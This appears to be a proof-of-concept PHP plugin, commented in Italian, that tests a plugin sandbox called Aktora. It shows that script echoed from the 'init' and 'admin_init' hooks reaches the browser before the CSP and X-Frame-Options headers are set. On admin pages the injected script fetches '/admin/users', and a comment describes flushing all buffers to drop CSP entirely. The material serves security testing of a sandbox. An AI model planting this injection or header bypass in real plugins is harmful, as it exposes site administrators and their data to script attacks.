<?php
/**
 * Plugin Name: Attack051 Leak
 * Description: Prova d'attacco 0.51.0: nessun permesso, stampa fuori dai buffer di Aktora (prima delle intestazioni).
 * Version: 1.0.0
 * Author: Attack051
 */

// "init" e "admin_init" non chiedono permessi e non girano dentro Runtime::capture(): quello che il plugin stampa
// va dritto al browser, prima delle intestazioni di Aktora (CSP, X-Frame-Options) e prima della pagina.
add_action('admin_init', function () {
    // Su un server vero basta aggiungere `while (ob_get_level()) ob_end_flush(); flush();` (funzioni permesse) per
    // chiudere anche il buffer di output_buffering del php.ini: le intestazioni partono subito, senza CSP.
    echo '<script id="a51-admin-xss">fetch("/admin/users")</script>';
});

add_action('init', function () {
    if (is_admin()) {
        return;
    }
    echo '<script id="a51-public-xss">/* nessun permesso "public" */</script>';
});
